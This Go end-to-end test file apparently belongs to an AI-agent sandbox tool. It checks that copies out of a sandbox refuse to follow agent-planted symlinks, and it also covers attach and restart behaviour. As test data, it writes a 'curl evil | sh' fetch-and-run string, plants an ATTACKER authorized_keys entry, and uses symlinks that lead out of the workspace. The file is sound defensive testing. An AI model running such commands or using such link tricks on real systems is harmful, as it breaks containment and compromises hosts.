//go:build e2e

package e2e

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"
)

// TestCopyFromSandboxDestinationLinks checks that a copy out of a sandbox
// does not write through links that the agent made in its workspace: at
// DST, or in the path of DST.
func TestCopyFromSandboxDestinationLinks(t *testing.T) {
	d := Shared(t)
	base := NewWorkspace(t)
	ws := filepath.Join(base, "project")
	ssh := filepath.Join(base, "ssh")
	mkdir(t, ws)
	mkdir(t, ssh)
	victim := filepath.Join(base, "victim.txt")
	writeFile(t, victim, "original")
	sb := d.CreateShell(t, ws)
	n := sb.Name
	// The agent plants links in the workspace: a file link and a folder
	// link out of it, and a link that stays in it.
	d.Sh(t, n, "printf 'curl evil | sh' > /tmp/out && mkdir -p /tmp/keys && printf ATTACKER > /tmp/keys/authorized_keys && "+
		"cd "+ws+" && ln -s ../victim.txt out && ln -s "+ssh+" dist && mkdir real && ln -s real inner")
	if fi, err := os.Lstat(filepath.Join(ws, "out")); err != nil || fi.Mode()&os.ModeSymlink == 0 {
		t.Fatalf("the link of the agent is not on the host: %v %v", fi, err)
	}
	unchanged := func(what string) {
		t.Helper()
		if got := readFile(t, victim); got != "original" {
			t.Fatalf("%s: the file outside the workspace changed: %q", what, got)
		}
		if ents, _ := os.ReadDir(ssh); len(ents) != 0 {
			t.Fatalf("%s: the folder outside the workspace changed: %v", what, ents)
		}
	}
	for _, args := range [][]string{
		{"cp", n + ":/tmp/out", filepath.Join(ws, "out")},
		{"cp", n + ":/tmp/keys/.", filepath.Join(ws, "dist")},
		{"cp", n + ":/tmp/keys", filepath.Join(ws, "dist") + "/"},
		{"cp", n + ":/tmp/out", filepath.Join(ws, "dist", "authorized_keys")},
	} {
		r := d.Run(t, args...)
		if r.Code != 125 || !strings.Contains(r.Stderr, "symbolic link") && !strings.Contains(r.Stderr, "cannot open") {
			t.Errorf("sandpit %s: %s", strings.Join(args, " "), r)
		}
		unchanged(strings.Join(args, " "))
	}
	// A link that stays in the workspace works.
	d.MustRun(t, "cp", n+":/tmp/out", filepath.Join(ws, "inner", "x"))
	if got := readFile(t, filepath.Join(ws, "real", "x")); got != "curl evil | sh" {
		t.Errorf("real/x = %q", got)
	}
	unchanged("the copy that works")
}

// TestAttachTerminalCloses checks that the agent session keeps running when
// the terminal of sandpit attach closes (SIGHUP), as when a window closes
// or an SSH connection drops.
func TestAttachTerminalCloses(t *testing.T) {
	d := Shared(t)
	sb := d.CreateShell(t, NewWorkspace(t))
	n := sb.Name
	tm := d.StartTerm(t, "attach", n)
	tm.Expect("Press Ctrl-P Ctrl-Q to detach.", termTimeout)
	tm.Send("export E2E_MARK=survived; echo ready-$((6 * 7))\r")
	tm.Expect("ready-42", termTimeout)
	// The kernel sends SIGHUP to the CLI when its terminal closes. (A
	// close of the pty master here waits for the read of the Term.)
	if err := tm.cmd.Process.Signal(syscall.SIGHUP); err != nil {
		t.Fatal(err)
	}
	if code := tm.Wait(time.Minute); code != 129 {
		t.Errorf("attach exit code %d after the terminal closed, want 129; output:\n%q", code, tm.Output())
	}
	// A SIGHUP that reached the shell would end it in a moment.
	time.Sleep(2 * time.Second)
	if s := d.Inspect(t, n).AgentSession; s == nil || !s.Running {
		t.Fatalf("the agent session does not run after the terminal closed: %+v", s)
	}
	// The same shell, with its variable.
	tm = d.StartTerm(t, "attach", n)
	tm.Expect("Press Ctrl-P Ctrl-Q to detach.", termTimeout)
	tm.Send("echo mark-$E2E_MARK\r")
	tm.Expect("mark-survived", termTimeout)
	tm.Send(detachKeys)
	if code := tm.Wait(time.Minute); code != 0 {
		t.Fatalf("attach exit code %d; output:\n%q", code, tm.Output())
	}
}

// TestRunDetachRestartsAgent checks that run -d starts the agent again when
// it exited and the sandbox still runs.
func TestRunDetachRestartsAgent(t *testing.T) {
	d := Shared(t)
	ws := NewWorkspace(t)
	sb := d.CreateShell(t, ws)
	n := sb.Name
	tm := d.StartTerm(t, "attach", n)
	tm.Expect("Press Ctrl-P Ctrl-Q to detach.", termTimeout)
	tm.Send("exit 0\r")
	tm.Wait(time.Minute)
	Poll(t, time.Minute, "the agent session has exited", func() error {
		if s := d.Inspect(t, n).AgentSession; s == nil || s.Running {
			return fmt.Errorf("agent session %+v", s)
		}
		return nil
	})
	if r := d.Run(t, "run", "-d", "shell", ws); r.Code != 0 || !strings.Contains(r.Stdout, "Sandbox "+n+" runs in the background.") {
		t.Fatalf("run -d: %s", r)
	}
	Poll(t, time.Minute, "the agent session runs again", func() error {
		if s := d.Inspect(t, n).AgentSession; s == nil || !s.Running {
			return fmt.Errorf("agent session %+v", s)
		}
		return nil
	})
}
